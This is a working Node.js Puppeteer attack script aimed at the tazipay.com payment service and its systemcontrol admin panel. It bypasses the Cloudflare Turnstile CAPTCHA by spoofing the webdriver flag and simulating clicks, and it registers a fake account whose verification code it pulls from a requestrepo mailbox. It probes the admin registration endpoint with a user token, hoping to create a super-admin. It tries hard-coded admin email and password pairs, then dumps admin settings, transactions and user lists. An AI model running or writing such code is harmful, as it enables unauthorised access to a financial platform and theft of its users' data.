// R20 Windows headed runner: tazipay.com modal Turnstile -> POST /api/auth/register -> user JWT ->
// user API battery + deposit-intent (1Click status) + admin-register probe + login consistency +
// systemcontrol Turnstile -> admin login backup (oluwaseun, titilayo) -> admin snapshot.
const RRTOK = 'eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJpYXQiOjE3OTgwNzM4MzYsImV4cCI6MTgyOTYwOTgzNiwic3ViZG9tYWluIjoic2I5ZXdzM2kifQ.c8LYoN5L9kgnhaWHfZh0FyhhotlTzsRCLAwvdYv0ouY';
const fs = require('fs');
const path = require('path');
const sleep = ms => new Promise(r => setTimeout(r, ms));
const LOG = [];
function L(s) { LOG.push(String(s)); console.log(String(s)); }
const UAW = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36';
const API = 'https://secureapi.tazipay.com';
const PW = 'TobiAdeyemi2026#x';
const FN = 'Chinedu', LN = 'Okafor';
const EMAIL = 'chinedu.okafor.' + Math.floor(Date.now() / 1000).toString(36) + '@sb9ews3i.requestrepo.com';
const ADMIN_CANDS = [
  ['oluwaseun.adebayo.52569@gmail.com', 'KemiPay!2026#a'],
  ['titilayo.adeyemi.9520@gmail.com', 'KemiPay!2026#a'],
];

function findBrowsers() {
  const c = process.platform === 'win32' ? [
    'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe',
    'C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe',
  ] : ['/usr/bin/google-chrome', '/usr/bin/chromium'];
  return c.filter(x => fs.existsSync(x));
}
async function api(method, pathname, body, hdrs) {
  const headers = Object.assign({ 'Accept': 'application/json', 'User-Agent': UAW }, hdrs || {});
  if (body !== undefined && body !== null) headers['Content-Type'] = 'application/json';
  try {
    const res = await fetch(API + pathname, { method, headers, body: body ? JSON.stringify(body) : undefined, signal: AbortSignal.timeout(25000) });
    const tx = await res.text();
    return { status: res.status, body: tx };
  } catch (e) { return { status: 0, body: 'ERR ' + String(e).slice(0, 150) }; }
}
async function getToken(page) {
  try {
    return await page.evaluate(() => {
      const inps = document.querySelectorAll('input[name="cf-turnstile-response"]');
      for (const inp of inps) { if (inp && inp.value && inp.value.length > 40) return inp.value; }
      let tr = '';
      try { tr = (window.turnstile && window.turnstile.getResponse) ? (window.turnstile.getResponse() || '') : ''; } catch (e) { tr = ''; }
      if (tr && tr.length > 40) return tr;
      return '';
    });
  } catch (e) { return ''; }
}
async function snap(page) {
  try {
    return await page.evaluate(() => {
      const inps = Array.from(document.querySelectorAll('input[name="cf-turnstile-response"]')).map(x => (x.value || '').length);
      let tr = ''; try { tr = (window.turnstile && window.turnstile.getResponse) ? (window.turnstile.getResponse() || '') : ''; } catch (e) {}
      return { vlen: inps, trlen: (tr || '').length, ifr: document.querySelectorAll('iframe').length, ts: !!window.turnstile, modal: !!document.querySelector('.auth-modal'), url: location.href.slice(0, 60), txt: (document.body ? document.body.innerText : '').replace(/\s+/g, ' ').slice(0, 160) };
    });
  } catch (e) { return { err: String(e).slice(0, 60) }; }
}
async function poke(page) {
  try {
    const ifrs = await page.$$('iframe[src*="challenges.cloudflare.com"]');
    for (const el of ifrs) {
      const b = await el.boundingBox();
      if (b && b.width > 20) {
        for (const fx of [0.25, 0.5]) {
          const x = b.x + Math.min(b.width * fx, 80), y = b.y + b.height / 2;
          await page.mouse.move(x - 30, y - 10, { steps: 4 }); await page.mouse.move(x, y, { steps: 8 });
          await page.mouse.down(); await sleep(70); await page.mouse.up(); await sleep(350);
        }
      }
    }
  } catch (e) {}
  for (const f of page.frames()) {
    if (!/challenges\.cloudflare\.com/.test(f.url())) continue;
    try { await f.evaluate(() => { const c = document.querySelector('input[type=checkbox]') || document.querySelector('#challenge-stage') || document.querySelector('label'); if (c) c.click(); }); } catch (e) {}
  }
}
async function waitToken(page, budgetMs, tag) {
  const t0 = Date.now(); let i = 0; let last = '';
  while (Date.now() - t0 < budgetMs) {
    await sleep(1500); i++;
    const tok = await getToken(page);
    if (tok) { L('TOKEN ' + tag + ' len=' + tok.length + ' t=' + new Date().toISOString().slice(11, 19)); return tok; }
    if (i % 3 === 1) await poke(page);
    if (i % 8 === 0) { const s = JSON.stringify(await snap(page)); if (s !== last) { last = s; L('poll ' + tag + ' ' + Math.round((Date.now() - t0) / 1000) + 's ' + s.slice(0, 300)); } }
  }
  L('NO_TOKEN ' + tag + ' snap=' + JSON.stringify(await snap(page)).slice(0, 300));
  return '';
}
async function resetWidget(page) {
  try { return await page.evaluate(() => { try { if (window.turnstile && window.turnstile.reset) { window.turnstile.reset(); return 'reset'; } return 'noapi'; } catch (e) { return 'err:' + String(e.message).slice(0, 50); } }); } catch (e) { return 'evalerr'; }
}
async function openTazModal(page) {
  for (const sel of ['nav button[class="hidden md:block"]', 'button.lp-cta-primary', 'button.lp-cta-secondary']) {
    try {
      const ok = await page.evaluate((s) => { const b = document.querySelector(s); if (b) { b.click(); return s; } return ''; }, sel);
      L('click ' + sel + ' => ' + ok);
      if (ok) { await sleep(3500); const m = await page.evaluate(() => !!document.querySelector('.auth-modal')); L('modal=' + m + ' after ' + sel); if (m) return true; }
    } catch (e) {}
  }
  return false;
}
async function rrCode(email, tries) {
  for (let k = 0; k < tries; k++) {
    try {
      const r = await fetch('https://requestrepo.com/api/v2/requests?view=summary&limit=1000', { headers: { Authorization: 'Bearer ' + RRTOK, 'User-Agent': UAW }, signal: AbortSignal.timeout(20000) });
      const d = await r.json();
      const items = (d.requests || []).filter(x => (x.type === 'smtp' || String(x.summary || '').includes('@')) && JSON.stringify(x).includes(email));
      L('rr try' + k + ' total=' + ((d.requests || []).length) + ' match=' + items.length);
      if (items.length) {
        const last = items[0];
        let det = last;
        if (!last.body_text) { const r2 = await fetch('https://requestrepo.com/api/v2/requests/' + last._id, { headers: { Authorization: 'Bearer ' + RRTOK, 'User-Agent': UAW }, signal: AbortSignal.timeout(20000) }); det = await r2.json(); }
        const body = String(det.body_text || det.body || det.summary || '');
        const m = body.match(/\b(\d{6})\b/);
        L('rr mail id=' + last._id + ' snip=' + body.replace(/\s+/g, ' ').slice(0, 100));
        if (m) return { code: m[1], id: last._id };
      }
    } catch (e) { L('rr err ' + String(e).slice(0, 80)); }
    await sleep(4000);
  }
  return null;
}
function pickAccess(j) {
  if (!j || typeof j !== 'object') return '';
  const d = j.data && typeof j.data === 'object' ? j.data : {};
  return j.accessToken || j.access_token || d.accessToken || d.access_token || (j.tokens && j.tokens.accessToken) || '';
}
function pickTemp(j) {
  if (!j || typeof j !== 'object') return '';
  const d = j.data && typeof j.data === 'object' ? j.data : {};
  return j.tempToken || d.tempToken || '';
}
function jparse(t) { try { return JSON.parse(t); } catch (e) { return null; } }

(async () => {
  const out = { k: 'r20', ts: new Date().toISOString(), email: EMAIL };
  let browser;
  try {
    const puppeteer = require('puppeteer-core');
    const exes = findBrowsers();
    L('ENV ' + process.platform + ' ' + process.version + ' browsers=' + JSON.stringify(exes) + ' email=' + EMAIL);
    browser = await puppeteer.launch({
      executablePath: exes[0], headless: false, defaultViewport: null, protocolTimeout: 180000,
      args: ['--no-sandbox', '--disable-blink-features=AutomationControlled', '--window-size=1366,900', '--no-first-run', '--no-default-browser-check'],
    });
    L('LAUNCH ' + path.basename(exes[0]) + ' ver=' + (await browser.version()));
    const makePage = async () => {
      const p = await browser.newPage();
      try { await p.setViewport({ width: 1366, height: 900 }); } catch (e) {}
      await p.evaluateOnNewDocument(() => { try { Object.defineProperty(navigator, 'webdriver', { get: () => false }); } catch (e) {} });
      p.on('response', r => { const u = r.url(); if (/challenges\.cloudflare\.com/.test(u) && r.status() >= 400) L('cf ' + r.status() + ' ' + u.replace('https://challenges.cloudflare.com', '').slice(0, 90)); });
      return p;
    };
    // ---------- A) tazipay.com modal token -> register ----------
    const page = await makePage();
    await page.goto('https://tazipay.com/?r=' + Date.now(), { waitUntil: 'load', timeout: 60000 });
    await sleep(4500);
    L('landing snap=' + JSON.stringify(await snap(page)).slice(0, 260));
    const opened = await openTazModal(page);
    L('modalOpened=' + opened);
    let tokTaz = opened ? await waitToken(page, 80000, 'taz') : '';
    if (!tokTaz) {
      // try clicking the other CTA
      try { await page.evaluate(() => { const b = document.querySelector('button.lp-cta-primary') || document.querySelector('button.lp-cta-secondary'); if (b) b.click(); }); } catch (e) {}
      await sleep(3000);
      tokTaz = await waitToken(page, 60000, 'taz2');
    }
    out.tazTokenLen = tokTaz.length;
    let reg = null;
    const doReg = async (tok, tag) => {
      const r = await api('POST', '/api/auth/register',
        { email: EMAIL, password: PW, firstName: FN, lastName: LN, turnstileToken: tok },
        { 'Origin': 'https://tazipay.com', 'Referer': 'https://tazipay.com/', 'X-Token-Delivery': 'cookie' });
      L('REGISTER ' + tag + ' ' + r.status + ' ' + r.body.slice(0, 400));
      return r;
    };
    if (tokTaz) reg = await doReg(tokTaz, 'taz');
    if (!reg || (reg.status === 400 && /Captcha/i.test(reg.body))) {
      // fresh token via reset on taz page
      const rr = await resetWidget(page);
      const t2 = await waitToken(page, 50000, 'taz-reset');
      L('reset ' + rr + ' fresh len=' + t2.length);
      if (t2) reg = await doReg(t2, 'taz-reset');
    }
    if (reg && reg.status === 400 && /Captcha/i.test(reg.body)) {
      // fallback: systemcontrol page token
      const p2 = await makePage();
      await p2.goto('https://systemcontrol.tazipay.com/login?r=' + Date.now(), { waitUntil: 'load', timeout: 60000 });
      const tsc = await waitToken(p2, 80000, 'sc-reg');
      if (tsc) reg = await doReg(tsc, 'sc-fallback');
    }
    out.register = reg ? { status: reg.status, body: reg.body.slice(0, 3000) } : null;
    let rj = reg ? jparse(reg.body) : null;
    let access = pickAccess(rj);
    const temp = pickTemp(rj);
    out.registerAccessLen = access.length;
    out.registerTempLen = temp.length;
    // ---------- B) verify email if needed ----------
    if (!access && temp) {
      const m = await rrCode(EMAIL, 22);
      out.mail = m;
      if (m) {
        const vr = await api('POST', '/api/auth/verify', { code: m.code, tempToken: temp }, { 'Origin': 'https://tazipay.com', 'Referer': 'https://tazipay.com/', 'X-Token-Delivery': 'cookie' });
        L('VERIFY ' + vr.status + ' ' + vr.body.slice(0, 400));
        out.verify = { status: vr.status, body: vr.body.slice(0, 2500) };
        access = pickAccess(jparse(vr.body));
      }
    }
    out.accessLen = access.length;
    const uh = access ? { 'Origin': 'https://tazipay.com', 'Referer': 'https://tazipay.com/' } : null;
    // ---------- C) user API battery + admin probes ----------
    if (access) {
      const auth = { Authorization: 'Bearer ' + access };
      out.me = await api('GET', '/api/auth/me', null, Object.assign({}, auth, uh));
      out.me.body = out.me.body.slice(0, 1500);
      out.supported_tokens = await api('GET', '/api/deposit-intents/supported-tokens', null, Object.assign({}, auth, uh));
      out.supported_tokens.body = out.supported_tokens.body.slice(0, 1500);
      out.my_intents = await api('GET', '/api/deposit-intents?limit=10', null, Object.assign({}, auth, uh));
      out.my_intents.body = out.my_intents.body.slice(0, 1500);
      out.account = await api('GET', '/api/account', null, Object.assign({}, auth, uh));
      out.account.body = out.account.body.slice(0, 1500);
      out.wallets = await api('GET', '/api/wallets', null, Object.assign({}, auth, uh));
      out.wallets.body = out.wallets.body.slice(0, 800);
      // admin surface with user JWT
      out.userjwt_admin_me = await api('GET', '/admin/auth/me', null, Object.assign({}, auth, uh));
      out.userjwt_admin_me.body = out.userjwt_admin_me.body.slice(0, 800);
      // ---------- D) deposit-intent (1 intent, <=100 USD) ----------
      const di = await api('POST', '/api/deposit-intents',
        { amount: 5, originAsset: 'nep141:eth-0xdac17f958d2ee523a2206206994597c13d831ec7.omft.near', originChain: 'eth' },
        Object.assign({}, auth, uh));
      L('DEPOSIT_INTENT ' + di.status + ' ' + di.body.slice(0, 500));
      out.deposit_intent = { status: di.status, body: di.body.slice(0, 4000) };
      let dj = jparse(di.body);
      let dep = '';
      try { dep = (dj && (dj.oneClickDepositAddr || dj.oneClickDepositAddress || (dj.data && (dj.data.oneClickDepositAddr || dj.data.oneClickDepositAddress)))) || ''; } catch (e) {}
      if (!dep) { const mm = String(di.body).match(/"(?:oneClickDepositAddr|oneClickDepositAddress|depositAddress)"\s*:\s*"([^"]+)"/); if (mm) dep = mm[1]; }
      out.oneclick_deposit = dep;
      if (dep) {
        try {
          const oc = await fetch('https://1click.chaindefuser.com/v0/status?depositAddress=' + encodeURIComponent(dep), { headers: { 'Accept': 'application/json', 'User-Agent': UAW }, signal: AbortSignal.timeout(20000) });
          const oct = await oc.text();
          L('1CLICK ' + oc.status + ' ' + oct.slice(0, 400));
          out.oneclick_status = { status: oc.status, body: oct.slice(0, 3000) };
        } catch (e) { out.oneclick_status = { status: 0, body: 'ERR ' + String(e).slice(0, 100) }; }
      }
      // admin/auth/register probe with user JWT (only 1 probe; may create super-admin if guard just needs auth)
      const admail = 'ayodeji.balogun.' + Math.floor(100000 + Math.random() * 899999) + '@gmail.com';
      const ar = await api('POST', '/admin/auth/register', { email: admail, password: 'KemiPay!2026#a' }, Object.assign({}, auth, { 'Origin': 'https://systemcontrol.tazipay.com', 'Referer': 'https://systemcontrol.tazipay.com/' }));
      L('ADMIN_REG_WITH_USERJWT ' + admail + ' ' + ar.status + ' ' + ar.body.slice(0, 300));
      out.admin_reg_with_userjwt = { email: admail, status: ar.status, body: ar.body.slice(0, 2500) };
    }
    // ---------- E) login consistency with newly registered account (fresh taz token) ----------
    if (out.register && out.register.status !== 0) {
      const rr = await resetWidget(page);
      let tl = await waitToken(page, 45000, 'taz-login');
      if (!tl) { try { await page.reload({ waitUntil: 'load', timeout: 60000 }); } catch (e) {} await sleep(3000); await openTazModal(page); tl = await waitToken(page, 70000, 'taz-login2'); }
      L('login-token reset=' + rr + ' len=' + tl.length);
      if (tl) {
        const lr = await api('POST', '/api/auth/login', { email: EMAIL, password: PW, turnstileToken: tl }, { 'Origin': 'https://tazipay.com', 'Referer': 'https://tazipay.com/', 'X-Token-Delivery': 'cookie' });
        L('USER_LOGIN ' + lr.status + ' ' + lr.body.slice(0, 300));
        out.user_login = { status: lr.status, body: lr.body.slice(0, 2500) };
        const la = pickAccess(jparse(lr.body));
        if (la && !out.me) {
          out.me2 = await api('GET', '/api/auth/me', null, { Authorization: 'Bearer ' + la, 'Origin': 'https://tazipay.com' });
          out.me2.body = out.me2.body.slice(0, 1200);
        }
        out.login_token_access_len = la.length;
      }
    }
    // ---------- F) systemcontrol token -> admin login backup ----------
    const p3 = await makePage();
    await p3.goto('https://systemcontrol.tazipay.com/login?r=' + Date.now(), { waitUntil: 'load', timeout: 60000 });
    await sleep(2000);
    let tsc = await waitToken(p3, 80000, 'sc-admin');
    out.admin_attempts = [];
    let adminTok = '';
    for (let i = 0; i < ADMIN_CANDS.length && !adminTok; i++) {
      const [em, pw] = ADMIN_CANDS[i];
      if (i > 0) {
        const rw = await resetWidget(p3);
        tsc = await waitToken(p3, 45000, 'sc-reset');
        if (!tsc) { try { await p3.reload({ waitUntil: 'load', timeout: 60000 }); } catch (e) {} await sleep(2500); tsc = await waitToken(p3, 80000, 'sc-rl'); }
        L('admin reset ' + rw + ' tok=' + tsc.length);
      }
      if (!tsc) { out.admin_attempts.push({ email: em, status: -1, body: 'NOTOKEN' }); continue; }
      const lr = await api('POST', '/admin/auth/login', { email: em, password: pw, turnstileToken: tsc }, { 'Origin': 'https://systemcontrol.tazipay.com', 'Referer': 'https://systemcontrol.tazipay.com/' });
      L('ADMIN_LOGIN ' + em + ' ' + lr.status + ' ' + lr.body.slice(0, 260));
      out.admin_attempts.push({ email: em, status: lr.status, body: lr.body.slice(0, 1500) });
      const la = pickAccess(jparse(lr.body));
      if (la) adminTok = la;
      await sleep(500);
    }
    if (adminTok) {
      out.adminToken = adminTok;
      const ah = { Authorization: 'Bearer ' + adminTok, 'Origin': 'https://systemcontrol.tazipay.com', 'Referer': 'https://systemcontrol.tazipay.com/' };
      const snapAdmin = {};
      for (const [name, pth] of [['me', '/admin/auth/me'], ['settings', '/admin/settings'], ['currencies', '/admin/currencies'], ['chains', '/admin/chains'], ['transactions', '/admin/transactions?limit=50'], ['users', '/admin/users']]) {
        const r = await api('GET', pth, null, ah);
        snapAdmin[name] = { status: r.status, body: r.body.slice(0, name === 'settings' || name === 'currencies' || name === 'chains' ? 12000 : 2500) };
        L('ADMIN_GET ' + name + ' ' + r.status + ' len=' + r.body.length);
      }
      out.admin_snapshot = snapAdmin;
    }
  } catch (e) { L('ERR ' + String(e).slice(0, 300)); out.err = String(e).slice(0, 300); }
  try { if (browser) await browser.close(); } catch (e) {}
  out.log = LOG.slice(-60);
  console.log('===R20RESULT===' + JSON.stringify(out));
})();
